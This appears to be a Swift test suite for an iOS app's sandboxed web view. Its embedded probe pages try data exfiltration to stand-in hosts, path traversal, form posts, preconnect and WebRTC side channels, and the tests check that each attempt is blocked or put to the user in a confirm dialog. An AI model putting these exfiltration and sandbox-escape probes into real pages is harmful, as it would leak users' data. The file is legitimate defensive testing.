        handler.webView(webView, stop: task)
        handler.webView(webView, start: task)
        #expect(await waitForMainActorCondition(timeout: .seconds(5)) { source.calls == 2 })
        source.release()

        #expect(await waitForMainActorCondition(timeout: .seconds(5)) { task.finishCount == 1 })
        #expect(await waitForMainActorConditionToStayTrue(for: .milliseconds(300)) { task.finishCount == 1 })
        #expect(task.responses.count == 1)
        #expect(String(decoding: task.body, as: UTF8.self) == "call-2")

        // A task stopped before its read finishes gets nothing at all.
        let stopped = RecordingSchemeTask("oppi-view://\(host)/page/other.txt")
        handler.webView(webView, start: stopped)
        #expect(await waitForMainActorCondition(timeout: .seconds(5)) { source.calls == 3 })
        handler.webView(webView, stop: stopped)
        source.release()
        #expect(await waitForMainActorConditionToStayTrue(for: .milliseconds(300)) {
            stopped.responses.isEmpty && stopped.finishCount == 0
        })
    }
}

// MARK: - Simulator integration tests (real WKWebView)

@MainActor
@Suite("Sandbox web host: simulator WKWebView security & folder loading")
struct SandboxWebHostIntegrationTests {
    private final class ProbeDelegate: NSObject, WKNavigationDelegate, WKUIDelegate, WKScriptMessageHandler {
        let allowedHost: String
        var didFinish = false
        /// Navigations the host decision cancelled outright.
        var cancelledNavigations: [String] = []
        /// Navigations the host decision handed to the app's opener (behind its confirm).
        var openedExternally: [String] = []
        /// Every navigation WebKit asked about, with the type it reported.
        var navigationTypes: [String: WKNavigationType] = [:]
        var refusedPopups: [String] = []
        var messages: [String] = []

        init(allowedHost: String) {
            self.allowedHost = allowedHost
        }

        func webView(
            _ webView: WKWebView,
            decidePolicyFor navigationAction: WKNavigationAction,
            decisionHandler: @escaping @MainActor @Sendable (WKNavigationActionPolicy) -> Void
        ) {
            let url = navigationAction.request.url?.absoluteString ?? "nil"
            navigationTypes[url] = navigationAction.navigationType
            switch SandboxWebHost.navigationDecision(
                .document,
                url: navigationAction.request.url,
                navigationType: navigationAction.navigationType,
                allowedViewHost: allowedHost
            ) {
            case .allow:
                decisionHandler(.allow)
            case .cancel:
                cancelledNavigations.append(url)
                decisionHandler(.cancel)
            case .openExternally(let link):
                openedExternally.append(link.absoluteString)
                decisionHandler(.cancel)
            }
        }

        func webView(
            _ webView: WKWebView,
            createWebViewWith configuration: WKWebViewConfiguration,
            for navigationAction: WKNavigationAction,
            windowFeatures: WKWindowFeatures
        ) -> WKWebView? {
            refusedPopups.append(navigationAction.request.url?.absoluteString ?? "nil")
            return nil
        }

        func webView(
            _ webView: WKWebView,
            requestMediaCapturePermissionFor origin: WKSecurityOrigin,
            initiatedByFrame frame: WKFrameInfo,
            type: WKMediaCaptureType,
            decisionHandler: @escaping @MainActor (WKPermissionDecision) -> Void
        ) {
            decisionHandler(.deny)
        }

        func webView(_ webView: WKWebView, didFinish navigation: WKNavigation!) {
            didFinish = true
        }

        func userContentController(_ userContentController: WKUserContentController, didReceive message: WKScriptMessage) {
            messages.append(String(describing: message.body))
        }
    }

    @Test("probe page enforces CSP, sibling fetch, cross-view isolation, and navigation/popup/form lockdown")
    func simulatorSecurityProbeEnforcesAllHostGuarantees() async throws {
        let fm = FileManager.default
        let libRoot = fm.temporaryDirectory.appendingPathComponent("oppi-lib-root-\(UUID().uuidString)", isDirectory: true)
        let libDir = libRoot.appendingPathComponent("Libraries/demo/1.0.0", isDirectory: true)
        try fm.createDirectory(at: libDir, withIntermediateDirectories: true)
        defer { try? fm.removeItem(at: libRoot) }
        try Data("export const libTag = 'bundled-demo-1.0.0';\n".utf8)
            .write(to: libDir.appendingPathComponent("demo.mjs"))

        let manifestJSON = """
        {
          "resources": "Oppi/Resources",
          "libraries": [{
            "name": "demo",
            "version": "1.0.0",
            "runtime": "web",
            "files": [{"path": "Libraries/demo/1.0.0/demo.mjs"}],
            "importMap": {"demo": "demo.mjs"}
          }]
        }
        """
        let manifest = try SandboxWebLibraryManifest.decode(from: Data(manifestJSON.utf8))
        let viewHost = SandboxWebHost.makeViewHost()
        let otherHost = SandboxWebHost.makeViewHost()

        let probeHTML = """
        <!doctype html>
        <html>
        <head>
          <meta charset="utf-8">
          <link rel="stylesheet" href="./style.css">
        </head>
        <body>
          <button id="inline-btn" onclick="window.__onclickRan = true;">Click</button>
          <a id="blank-link" target="_blank" href="https://example.com/blank">Blank</a>
          <a id="blank-same-origin" target="_blank" href="./data.csv">BlankSame</a>
          <a id="exfil-link" href="https://example.com/exfil">Exfil</a>
          <form id="post-form" method="post" action="https://example.com/submit">
            <input name="x" value="1">
          </form>
          <script>
            window.__inlineRan = true;
            document.getElementById("inline-btn").click();
          </script>
          <script src="https://example.com/external.js"></script>
          <script src="other-scheme://host/external.js"></script>
          <script type="module">
            import { libTag } from "demo";
            import { siblingTag } from "./helper.js";

            async function tryFetch(url) {
              try {
                const res = await fetch(url);
                const text = await res.text();
                return `OK:${res.status}:${text.trim()}`;
              } catch (err) {
                return `ERR:${String(err)}`;
              }
            }

            const sameOriginFetch = await tryFetch("./data.csv");
            const missingFetch = await tryFetch("./nope.csv");
            const traversalFetch = await tryFetch("./%2e%2e/secret.txt");
            const crossViewFetch = await tryFetch("oppi-view://\(otherHost)/page/data.csv");
            const httpsFetch = await tryFetch("https://example.com/");
            // In-memory payloads a model loader fetches: never the network.
            const blobFetch = await tryFetch(URL.createObjectURL(new Blob(["x"])));
            const dataFetch = await tryFetch("data:text/plain,x");

            const popupResult = window.open("https://example.com/popup", "_blank");
            // A script-made click carrying page data, with no user gesture.
            const exfil = document.getElementById("exfil-link");
            exfil.href = "https://example.com/exfil?d=" + encodeURIComponent(sameOriginFetch);
            exfil.click();
            document.getElementById("blank-link").click();
            document.getElementById("post-form").submit();
            window.location.href = "https://example.com/redirect";

            await new Promise(r => setTimeout(r, 250));
            window.__securityResult = {
              origin: location.origin,
              href: location.href,
              cssApplied: getComputedStyle(document.body).backgroundColor,
              inlineRan: !!window.__inlineRan,
              onclickRan: !!window.__onclickRan,
              libTag,
              siblingTag,
              sameOriginFetch,
              missingFetch,
              traversalFetch,
              crossViewFetch,
              httpsFetch,
              blobFetch,
              dataFetch,
              popupWasNil: popupResult === null,
              violations: window.__violations || []
            };
            window.__securityDone = true;
          </script>
        </body>
        </html>
        """

        let pageSource = MemoryPageSource(files: [
            "index.html": (Data(probeHTML.utf8), "text/html"),
            "style.css": (Data("body { background-color: rgb(18, 34, 56); }".utf8), "text/css"),
            "helper.js": (Data("export const siblingTag = 'sibling-esm-ok';".utf8), "text/javascript"),
            "data.csv": (Data("k,v\nok,1\n".utf8), "text/csv"),
        ])

        let handler = SandboxWebSchemeHandler(
            viewHost: viewHost,
            pageSource: pageSource,
            manifest: manifest,
            libraryResourceRootURL: libRoot
        )
        let delegate = ProbeDelegate(allowedHost: viewHost)
        let config = SandboxWebHost.makeHostedDocumentConfiguration(schemeHandler: handler)
        #expect(await SandboxWebHost.installNetworkBlocker(in: config.userContentController))
        config.userContentController.add(delegate, name: "probe")
        config.userContentController.addUserScript(WKUserScript(
            source: """
            window.__violations = [];
            document.addEventListener("securitypolicyviolation", e => {
              window.__violations.push(`${e.effectiveDirective}:${e.blockedURI}`);
            });
            """,
            injectionTime: .atDocumentStart,
            forMainFrameOnly: true
        ))

        let window = makeTestWindow(frame: CGRect(x: 0, y: 0, width: 320, height: 480))
        let webView = WKWebView(frame: window.bounds, configuration: config)
        webView.navigationDelegate = delegate
        webView.uiDelegate = delegate
        window.addSubview(webView)
        window.isHidden = false
        defer { window.isHidden = true }

        let entryURL = try #require(SandboxWebHost.pageURL(viewHost: viewHost, relativePath: "index.html"))
        webView.load(URLRequest(url: entryURL))
        #expect(await waitForMainActorCondition(timeout: .seconds(10)) { delegate.didFinish })

        let deadline = ContinuousClock.now + .seconds(10)
        while ContinuousClock.now < deadline {
            if let done = try? await webView.evaluateJavaScript("Boolean(window.__securityDone)") as? Bool, done {
                break
            }
            try? await Task.sleep(for: .milliseconds(50))
        }

        let result = try #require(try await webView.evaluateJavaScript("window.__securityResult") as? [String: Any])
        let violations = (result["violations"] as? [String]) ?? []

        // Origin stayed pinned on our own view host despite location.href / window.open / form post / target=_blank.
        #expect(result["origin"] as? String == "oppi-view://\(viewHost)")
        #expect(result["href"] as? String == entryURL.absoluteString)
        #expect(webView.url?.absoluteString == entryURL.absoluteString)

        // Sibling CSS, ES module, import-map library, inline script, and onclick all ran.
        #expect(result["cssApplied"] as? String == "rgb(18, 34, 56)")
        #expect(result["inlineRan"] as? Bool == true)
        #expect(result["onclickRan"] as? Bool == true)
        #expect(result["libTag"] as? String == "bundled-demo-1.0.0")
        #expect(result["siblingTag"] as? String == "sibling-esm-ok")

        // Same-origin sibling fetch allowed; missing -> 404; traversal -> 403; cross-view & https -> blocked by CSP.
        #expect((result["sameOriginFetch"] as? String)?.hasPrefix("OK:200:") == true)
        #expect((result["missingFetch"] as? String)?.hasPrefix("OK:404:") == true)
        #expect((result["traversalFetch"] as? String)?.hasPrefix("OK:403:") == true)
        #expect((result["crossViewFetch"] as? String)?.hasPrefix("ERR:") == true)
        #expect((result["httpsFetch"] as? String)?.hasPrefix("ERR:") == true)
        #expect(result["blobFetch"] as? String == "OK:200:x")
        #expect(result["dataFetch"] as? String == "OK:200:x")
        #expect(result["popupWasNil"] as? Bool == true)

        // CSP violations recorded for external scripts, cross-view fetch, https fetch, and form-action.
        #expect(violations.contains { $0.contains("https://example.com/external.js") })
        #expect(violations.contains { $0.contains("other-scheme://host/external.js") })
        #expect(violations.contains { $0.contains("oppi-view://\(otherHost)/page/data.csv") })
        #expect(violations.contains { $0.contains("https://example.com/") })
        #expect(violations.contains { $0.hasPrefix("form-action:") })

        // Off-scheme navigation & external target=_blank cancelled; unprompted window.open returned null.
        #expect(delegate.cancelledNavigations.contains { $0.hasPrefix("https://example.com/redirect") })
        #expect(!delegate.openedExternally.contains { $0.hasPrefix("https://example.com/redirect") })

        // WebKit reports a script's `a.click()` with no gesture as a tapped link, so the
        // host decision alone would hand it to the opener: HTMLRenderView's confirm is
        // what stands between it and the browser (see the HTMLRenderView test below).
        let exfilURL = try #require(delegate.openedExternally.first { $0.hasPrefix("https://example.com/exfil?d=") })
        #expect(delegate.navigationTypes[exfilURL] == .linkActivated)
        #expect(!delegate.cancelledNavigations.contains(exfilURL))

        // User-activated external target=_blank is cancelled in decidePolicyFor;
        // user-activated same-origin target=_blank reaches createWebViewWith and returns nil.
        _ = try? await webView.evaluateJavaScript("document.getElementById('blank-link').click()")
        _ = try? await webView.evaluateJavaScript("document.getElementById('blank-same-origin').click()")
        #expect(await waitForMainActorCondition(timeout: .seconds(5)) {
            (delegate.cancelledNavigations + delegate.openedExternally).contains { $0.hasPrefix("https://example.com/blank") }
                && delegate.refusedPopups.contains { $0.contains("/page/data.csv") }
        })
        #expect(webView.url?.absoluteString == entryURL.absoluteString)
    }

    @Test("a sibling SVG the page navigates to runs under the hosted CSP and cannot reach the network")
    func siblingSVGNavigationStaysOffline() async throws {
        let viewHost = SandboxWebHost.makeViewHost()
        let svg = """
        <svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><script><![CDATA[
          window.__violations = [];
          document.addEventListener("securitypolicyviolation", e => window.__violations.push(e.effectiveDirective + ":" + e.blockedURI));
          (async () => {
            let sibling = "", remote = "";
            try { const r = await fetch("./data.csv"); sibling = "OK:" + (await r.text()).trim(); } catch (e) { sibling = "ERR"; }
            try { await fetch("https://example.com/leak?d=" + encodeURIComponent(sibling), {mode: "no-cors"}); remote = "OK"; } catch (e) { remote = "ERR"; }
            await new Promise(r => setTimeout(r, 100));
            window.__svgResult = JSON.stringify({sibling, remote, violations: window.__violations});
          })();
        ]]></script></svg>
        """
        let handler = SandboxWebSchemeHandler(
            viewHost: viewHost,
            pageSource: MemoryPageSource(files: [
                "index.html": (Data("<!doctype html><script>location.href = './x.svg';</script>".utf8), "text/html"),
                "x.svg": (Data(svg.utf8), "image/svg+xml"),
                "data.csv": (Data("secret-row".utf8), "text/csv"),
            ]),
            manifest: .empty
        )
        let delegate = ProbeDelegate(allowedHost: viewHost)
        let window = makeTestWindow(frame: CGRect(x: 0, y: 0, width: 320, height: 480))
        let configuration = SandboxWebHost.makeHostedDocumentConfiguration(schemeHandler: handler)
        #expect(await SandboxWebHost.installNetworkBlocker(in: configuration.userContentController))
        let webView = WKWebView(frame: window.bounds, configuration: configuration)
        webView.navigationDelegate = delegate
        webView.uiDelegate = delegate
        window.addSubview(webView)
        window.isHidden = false
        defer { window.isHidden = true }

        webView.load(URLRequest(url: try #require(SandboxWebHost.pageURL(viewHost: viewHost, relativePath: "index.html"))))
        var raw: String?
        let deadline = ContinuousClock.now + .seconds(10)
        while ContinuousClock.now < deadline, raw == nil {
            raw = try? await webView.evaluateJavaScript("window.__svgResult || null") as? String
            if raw == nil { try? await Task.sleep(for: .milliseconds(50)) }
        }
        #expect(webView.url?.absoluteString == "oppi-view://\(viewHost)/page/x.svg")
        let json = try #require(raw)
        let result = try #require(try JSONSerialization.jsonObject(with: Data(json.utf8)) as? [String: Any])
        let violations = (result["violations"] as? [String]) ?? []
        // The SVG may read its own folder, never send it anywhere.
        #expect(result["sibling"] as? String == "OK:secret-row")
        #expect(result["remote"] as? String == "ERR")
        #expect(violations.contains { $0.hasPrefix("connect-src:https://example.com") }, "\(violations)")
    }

    /// CSP does not govern preconnect; the hosted network blocker and dead-end proxy do.
    /// The target is a host name, as an attacker's would be: the proxy gets it unresolved.
    @Test("hosted page: preconnect, fetch and img open no connection; a link still goes to the opener")
    func preconnectOpensNoConnection() async throws {
        // Control: with the proxy cleared, the same preconnect reaches the listener.
        let control = try LoopbackListener(parameters: .tcp)
        defer { control.cancel() }
        let controlPort = try #require(await control.ready())
        try await loadSideChannelPage("""
        <!doctype html><html><head><link rel="preconnect" href="http://localhost:\(controlPort)"></head>
        <body><script>setTimeout(() => { window.__probe = "done"; }, 3000);</script></body></html>
        """, guarded: false)
        #expect(control.connectionCount > 0)

        let tcp = try LoopbackListener(parameters: .tcp)
        defer { tcp.cancel() }
        let port = try #require(await tcp.ready())
        let origin = "http://localhost:\(port)"
        let (raw, delegate) = try await loadSideChannelPage("""
        <!doctype html><html><head>
        <script>
          window.__violations = [];
          document.addEventListener("securitypolicyviolation", e => window.__violations.push(e.effectiveDirective + ":" + e.blockedURI));
        </script>
        <link rel="preconnect" href="\(origin)">
        <link rel="preconnect" href="https://localhost:\(port)">
        <link rel="dns-prefetch" href="http://oppi-dns-prefetch-probe.invalid">
        </head><body>
        <img src="\(origin)/img.png">
        <a id="link" href="\(origin)/link">Link</a>
        <script>
        (async () => {
          let fetched;
          try { await fetch("\(origin)/fetch", {mode: "no-cors"}); fetched = "OK"; } catch (e) { fetched = "ERR"; }
          document.getElementById("link").click();
          await new Promise(r => setTimeout(r, 3000));
          window.__probe = JSON.stringify({fetched, violations: window.__violations});
        })();
        </script></body></html>
        """)
        let json = try #require(raw)
        let result = try #require(try JSONSerialization.jsonObject(with: Data(json.utf8)) as? [String: Any])
        let violations = (result["violations"] as? [String]) ?? []
        #expect(tcp.connectionCount == 0)
        // CSP still blocks fetch and images before the proxy is ever reached.
        #expect(result["fetched"] as? String == "ERR")
        #expect(violations.contains("connect-src:\(origin)/fetch"), "\(violations)")
        #expect(violations.contains("img-src:\(origin)/img.png"), "\(violations)")
        // A link is unchanged: it goes to the app's opener (behind HTMLRenderView's confirm).
        #expect(delegate.openedExternally == ["\(origin)/link"])
    }

    /// Network framework never proxies a loopback, own-address or link-local IP
    /// literal; the network blocker stops those before a connection starts.
    /// A link-local target has no listener here: the probe page includes it, and
    /// only a packet watch on the host can see its connection attempt.
    @Test("HTMLRenderView: preconnect to a loopback or own-address IP literal opens no connection")
    func preconnectToUnproxiedLiteralsOpensNoConnection() async throws {
        var listeners: [LoopbackListener] = []
        defer { listeners.forEach { $0.cancel() } }
        var links = ["http://169.254.77.77:47777"]
        for address in ["127.0.0.1", "::1"] + (Self.ownIPv4Address().map { [$0] } ?? []) {
            let listener = try LoopbackListener(parameters: .tcp, host: NWEndpoint.Host(address))
            listeners.append(listener)
            let port = try #require(await listener.ready())
            let literal = address.contains(":") ? "[\(address)]" : address
            links += ["http://\(literal):\(port)", "https://\(literal):\(port)"]
        }
        let html = """
        <!doctype html><html><head>
        \(links.map { "<link rel=\"preconnect\" href=\"\($0)\">" }.joined())
        </head><body><script>setTimeout(() => { window.__probe = "done"; }, 3000);</script></body></html>
        """

        // Control: with no proxy and no blocker, the same page reaches every listener.
        try await loadSideChannelPage(html, guarded: false)
        #expect(listeners.allSatisfy { $0.connectionCount > 0 }, "\(listeners.map(\.connectionCount))")
        let before = listeners.map(\.connectionCount)

        let context = try #require(SandboxWebPageContext(
            pageSource: MemoryPageSource(files: ["index.html": (Data(html.utf8), "text/html")]),
            entryRelativePath: "index.html"
        ))
        let renderView = HTMLRenderView(htmlString: html, reviewCommentRouter: nil, sourceContext: nil, pageContext: context)
        let window = makeTestWindow(frame: CGRect(x: 0, y: 0, width: 320, height: 480))
        renderView.frame = window.bounds
        window.addSubview(renderView)
        window.isHidden = false
        window.layoutIfNeeded()
        defer { window.isHidden = true }
        var probe: String?
        let deadline = ContinuousClock.now + .seconds(15)
        while ContinuousClock.now < deadline, probe == nil {
            probe = try? await renderView.webViewForTesting.evaluateJavaScript("window.__probe || null") as? String
            if probe == nil { try? await Task.sleep(for: .milliseconds(100)) }
        }
        #expect(probe == "done")
        try? await Task.sleep(for: .milliseconds(500))
        #expect(listeners.map(\.connectionCount) == before)
    }

    /// This device's first IPv4 address that is neither loopback nor link-local.
    private static func ownIPv4Address() -> String? {
        var list: UnsafeMutablePointer<ifaddrs>?
        guard getifaddrs(&list) == 0, let first = list else { return nil }
        defer { freeifaddrs(list) }
        for entry in sequence(first: first, next: { $0.pointee.ifa_next }) {
            guard let address = entry.pointee.ifa_addr, address.pointee.sa_family == UInt8(AF_INET) else { continue }
            var host = [CChar](repeating: 0, count: Int(NI_MAXHOST))
            guard getnameinfo(address, socklen_t(address.pointee.sa_len), &host, socklen_t(host.count), nil, 0, NI_NUMERICHOST) == 0 else { continue }
            let text = String(decoding: host.prefix { $0 != 0 }.map { UInt8(bitPattern: $0) }, as: UTF8.self)
            if !text.hasPrefix("127.") && !text.hasPrefix("169.254.") { return text }
        }
        return nil
    }

    @Test("hosted page: WebRTC ICE gathering sends nothing to a STUN host")
    func webRTCSendsNothingToSTUN() async throws {
        let udp = try LoopbackListener(parameters: .udp)
        defer { udp.cancel() }
        let port = try #require(await udp.ready())
        // A STUN hostname: resolving it is itself a DNS lookup the page chose.
        // The page tries every way back to a constructor, then uses any it found.
        let (raw, _) = try await loadSideChannelPage("""
        <!doctype html><html><body><script>
        (async () => {
          const r = {};
          const found = [];
          const keep = c => { if (typeof c === "function") found.push(c); };
          r.typeofPC = typeof RTCPeerConnection;
          r.deleted = delete window.RTCPeerConnection;
          r.afterDelete = typeof window.RTCPeerConnection;
          const d = Object.getOwnPropertyDescriptor(window, "RTCPeerConnection");
          r.descriptor = d ? [String(d.value), d.writable, d.configurable].join(",") : "none";
          try { Object.defineProperty(window, "RTCPeerConnection", {value: function () {}}); r.redefine = "OK"; } catch (e) { r.redefine = "threw"; }
          window.RTCPeerConnection = function () {};
          r.afterAssign = typeof window.RTCPeerConnection;
          r.webkit = typeof window.webkitRTCPeerConnection;
          r.present = Object.getOwnPropertyNames(window).filter(n => /^(webkit)?RTC/.test(n) && typeof window[n] !== "undefined");
          r.mediaDevices = typeof navigator.mediaDevices;
          const md = Object.getOwnPropertyDescriptor(Navigator.prototype, "mediaDevices");
          r.mediaDevicesGetter = md && md.get ? typeof md.get.call(navigator) : typeof (md && md.value);
          const frame = document.createElement("iframe");
          document.body.appendChild(frame);
          r.iframeNow = frame.contentWindow ? typeof frame.contentWindow.RTCPeerConnection : "no-window";
          keep(frame.contentWindow && frame.contentWindow.RTCPeerConnection);
          await new Promise(res => setTimeout(res, 300));
          r.iframeLater = frame.contentWindow ? typeof frame.contentWindow.RTCPeerConnection : "no-window";
          keep(frame.contentWindow && frame.contentWindow.RTCPeerConnection);
          const popup = window.open("about:blank");
          r.popup = popup === null ? "null" : typeof popup.RTCPeerConnection;
          keep(popup && popup.RTCPeerConnection);
          keep(window.RTCPeerConnection);
          keep(window.webkitRTCPeerConnection);
          for (const PC of found) {
            try {
              const pc = new PC({iceServers: [{urls: "stun:localhost:\(port)"}]});
              pc.createDataChannel("x");
              await pc.setLocalDescription(await pc.createOffer());
            } catch (e) {}
          }
          r.recovered = found.length;
          await new Promise(res => setTimeout(res, 2500));
          window.__probe = JSON.stringify(r);
        })();
        </script></body></html>
        """)
        let json = try #require(raw)
        let result = try #require(try JSONSerialization.jsonObject(with: Data(json.utf8)) as? [String: Any])
        #expect(result["typeofPC"] as? String == "undefined")
        #expect(result["deleted"] as? Bool == false)
        #expect(result["afterDelete"] as? String == "undefined")
        #expect(result["descriptor"] as? String == "undefined,false,false")
        #expect(result["redefine"] as? String == "threw")
        #expect(result["afterAssign"] as? String == "undefined")
        #expect(result["webkit"] as? String == "undefined")
        #expect((result["present"] as? [String]) == [])
        #expect(result["mediaDevices"] as? String == "undefined")
        #expect(result["mediaDevicesGetter"] as? String == "undefined")
        #expect(["undefined", "no-window"].contains(result["iframeNow"] as? String ?? ""), "\(result)")
        #expect(["undefined", "no-window"].contains(result["iframeLater"] as? String ?? ""), "\(result)")
        #expect(result["popup"] as? String == "null")
        #expect(result["recovered"] as? Int == 0)
        #expect(udp.connectionCount == 0)
    }

    /// Loads `html` as a hosted page and returns its `window.__probe` once set,
    /// with the delegate that saw its navigations. `guarded: false` leaves out
    /// the hosted proxy and network blocker, for a control run.
    @discardableResult
    private func loadSideChannelPage(
        _ html: String,
        guarded: Bool = true
    ) async throws -> (probe: String?, delegate: ProbeDelegate) {
        let viewHost = SandboxWebHost.makeViewHost()
        let handler = SandboxWebSchemeHandler(
            viewHost: viewHost,
            pageSource: MemoryPageSource(files: ["index.html": (Data(html.utf8), "text/html")]),
            manifest: .empty
        )
        let delegate = ProbeDelegate(allowedHost: viewHost)
        let configuration = SandboxWebHost.makeHostedDocumentConfiguration(schemeHandler: handler)
        if guarded {
            #expect(await SandboxWebHost.installNetworkBlocker(in: configuration.userContentController))
        } else {
            configuration.websiteDataStore.proxyConfigurations = []
        }
        let window = makeTestWindow(frame: CGRect(x: 0, y: 0, width: 320, height: 480))
        let webView = WKWebView(frame: window.bounds, configuration: configuration)
        webView.navigationDelegate = delegate
        webView.uiDelegate = delegate
        window.addSubview(webView)
        window.isHidden = false
        defer { window.isHidden = true }
        webView.load(URLRequest(url: try #require(SandboxWebHost.pageURL(viewHost: viewHost, relativePath: "index.html"))))

        var probe: String?
        let deadline = ContinuousClock.now + .seconds(15)
        while ContinuousClock.now < deadline, probe == nil {
            probe = try? await webView.evaluateJavaScript("window.__probe || null") as? String
            if probe == nil { try? await Task.sleep(for: .milliseconds(100)) }
        }
        // Let a connection the page started reach the listener.
        try? await Task.sleep(for: .milliseconds(500))
        return (probe, delegate)
    }

    @Test("HTMLRenderView asks before a hosted page's script-made link click reaches the opener")
    func hostedScriptClickNeedsConfirm() async throws {
        let html = """
        <!doctype html><html><body>
        <a id="go" href="https://example.com/exfil">Go</a>
        <script type="module">
          const data = await (await fetch("./data.csv")).text();
          const link = document.getElementById("go");
          link.href = "https://example.com/exfil?d=" + encodeURIComponent(data.trim());
          link.click();
        </script>
        </body></html>
        """
        let context = try #require(SandboxWebPageContext(
            pageSource: MemoryPageSource(files: [
                "index.html": (Data(html.utf8), "text/html"),
                "data.csv": (Data("secret-row".utf8), "text/csv"),
            ]),
            entryRelativePath: "index.html"
        ))
        let renderView = HTMLRenderView(htmlString: html, reviewCommentRouter: nil, sourceContext: nil, pageContext: context)
        let (root, recorder) = makeRecordingAppRoot()
        let window = makeAppRootWindow(root)
        let host = UIViewController()
        window.rootViewController = host
        renderView.frame = host.view.bounds
        host.view.addSubview(renderView)
        window.layoutIfNeeded()
        defer {
            host.presentedViewController?.dismiss(animated: false)
            window.isHidden = true
        }

        #expect(await waitForMainActorCondition(timeout: .seconds(10)) { host.presentedViewController != nil })
        let confirm = try #require(host.presentedViewController as? UIAlertController)
        // The full address, page data and all, is what the person reads.
        #expect(confirm.title == "Open Link?")
        #expect(confirm.message == "https://example.com/exfil?d=secret-row")
        #expect(confirm.actions.map(\.accessibilityIdentifier) == ["sandbox-web.open-link", "sandbox-web.open-link-cancel"])
        // Nothing reached the opener: only the confirm's Open does.
        #expect(recorder.requests.isEmpty)
        #expect(renderView.webViewForTesting.url?.absoluteString == renderView.hostedEntryURLForTesting?.absoluteString)
    }

    @Test("HTMLRenderView shows one confirm at a time, and none after Cancel until the next load")
    func hostedClickLoopAsksOncePerLoad() async throws {
        let html = """
        <!doctype html><html><body>
        <a id="go" href="https://example.com/again">Go</a>
        <script>
          window.__clicks = 0;
          setInterval(() => { window.__clicks += 1; document.getElementById("go").click(); }, 100);
        </script>
        </body></html>
        """
        let context = try #require(SandboxWebPageContext(
            pageSource: MemoryPageSource(files: ["index.html": (Data(html.utf8), "text/html")]),
            entryRelativePath: "index.html"
        ))
        let renderView = HTMLRenderView(htmlString: html, reviewCommentRouter: nil, sourceContext: nil, pageContext: context)
        let (root, recorder) = makeRecordingAppRoot()
        let window = makeAppRootWindow(root)
        let host = UIViewController()
        window.rootViewController = host
        renderView.frame = host.view.bounds
        host.view.addSubview(renderView)
        window.layoutIfNeeded()
        defer {
            host.presentedViewController?.dismiss(animated: false)
            window.isHidden = true
        }
        let clicks = { () async -> Int in
            (try? await renderView.webViewForTesting.evaluateJavaScript("window.__clicks || 0") as? Int) ?? 0
        }

        // While the confirm is up, the clicking page gets no second one.
        #expect(await waitForMainActorCondition(timeout: .seconds(10)) { host.presentedViewController is UIAlertController })
        let first = try #require(host.presentedViewController as? UIAlertController)
        #expect(await waitForMainActorConditionToStayTrue(for: .milliseconds(500)) { host.presentedViewController === first })

        // After Open, the next click brings one new confirm.
        try await tap("sandbox-web.open-link", on: first)
        #expect(recorder.requests.count == 1)
        #expect(await waitForMainActorCondition(timeout: .seconds(5)) {
            host.presentedViewController is UIAlertController && host.presentedViewController !== first
        })
        let second = try #require(host.presentedViewController as? UIAlertController)
        #expect(await waitForMainActorConditionToStayTrue(for: .milliseconds(500)) { host.presentedViewController === second })

        // After Cancel, the page keeps clicking and nothing comes back.
        try await tap("sandbox-web.open-link-cancel", on: second)
        let clicksAfterCancel = await clicks()
        #expect(await waitForMainActorConditionToStayTrue(for: .milliseconds(1500)) { host.presentedViewController == nil })
        #expect(await clicks() > clicksAfterCancel + 5)
        #expect(recorder.requests.count == 1)

        // A new load asks again.
        renderView.load(html + "<!-- reloaded -->")
        #expect(await waitForMainActorCondition(timeout: .seconds(10)) { host.presentedViewController is UIAlertController })
        #expect(host.presentedViewController !== second)
        #expect(recorder.requests.count == 1)
    }

    /// Taps a confirm button the way UIKit does: the alert closes, then the handler runs.
    private func tap(_ identifier: String, on alert: UIAlertController) async throws {
        let action = try #require(alert.actions.first { $0.accessibilityIdentifier == identifier })
        typealias Handler = @convention(block) (UIAlertAction) -> Void
        let block = unsafeBitCast(try #require(action.value(forKey: "handler") as AnyObject?), to: Handler.self)
        alert.dismiss(animated: false)
        block(action)
        #expect(await waitForMainActorCondition(timeout: .seconds(5)) { alert.presentingViewController == nil })
    }

    @Test("HTMLRenderView loads local folder sibling assets over oppi-view and keeps Pick Element working")
    func htmlRenderViewLoadsLocalFolderAndSupportsPickElement() async throws {
        let fm = FileManager.default
        let dir = fm.temporaryDirectory.appendingPathComponent("oppi-html-view-\(UUID().uuidString)", isDirectory: true)
        try fm.createDirectory(at: dir, withIntermediateDirectories: true)
        defer { try? fm.removeItem(at: dir) }

        let html = """
        <!doctype html>
        <html>
        <head>
          <meta charset="utf-8">
          <link rel="stylesheet" href="./style.css">
        </head>
        <body>
          <h1 id="headline">Hosted Page</h1>
          <script type="module" src="./boot.js"></script>
        </body>
        </html>
        """
        try Data(html.utf8).write(to: dir.appendingPathComponent("index.html"))
        try Data("h1 { color: rgb(2, 132, 199); }".utf8).write(to: dir.appendingPathComponent("style.css"))
        try Data("document.getElementById('headline').dataset.boot = 'yes';".utf8)
            .write(to: dir.appendingPathComponent("boot.js"))

        let context = try #require(SandboxWebPageContext(
            pageSource: LocalFolderPageSource(rootURL: dir),
            entryRelativePath: "index.html"
        ))
        let router = ReviewCommentSelectionRouter(dispatch: { _ in })
        let sourceContext = ReviewCommentSourceContext(
            sessionId: "sess-1",
            surface: .fullScreenSource,
            filePath: "demo/index.html"
        )
        let renderView = HTMLRenderView(
            htmlString: html,
            reviewCommentRouter: router,
            sourceContext: sourceContext,
            pageContext: context
        )
        let window = makeTestWindow(frame: CGRect(x: 0, y: 0, width: 390, height: 700))
        window.addSubview(renderView)
        renderView.frame = window.bounds
        window.isHidden = false
        window.layoutIfNeeded()
        defer { window.isHidden = true }

        #expect(await waitForMainActorCondition(timeout: .seconds(10)) { renderView.isRenderReady })
        #expect(renderView.hostedViewHostForTesting != nil)
        #expect(renderView.webViewForTesting.url?.scheme == SandboxWebHost.viewScheme)
        #expect(renderView.webViewForTesting.uiDelegate === renderView)

        let deadline = ContinuousClock.now + .seconds(5)
        var bootValue: String?
        while ContinuousClock.now < deadline {
            bootValue = try? await renderView.webViewForTesting.evaluateJavaScript(
                "document.getElementById('headline')?.dataset?.boot || ''"
            ) as? String
            if bootValue == "yes" { break }
            try? await Task.sleep(for: .milliseconds(50))
        }
        #expect(bootValue == "yes")

        let color = try await renderView.webViewForTesting.evaluateJavaScript(
            "getComputedStyle(document.getElementById('headline')).color"
        ) as? String
        #expect(color == "rgb(2, 132, 199)")

        // Pick Element still initializes and enters pick mode on the oppi-view hosted page.
        #expect(renderView.elementPicker.canPick)
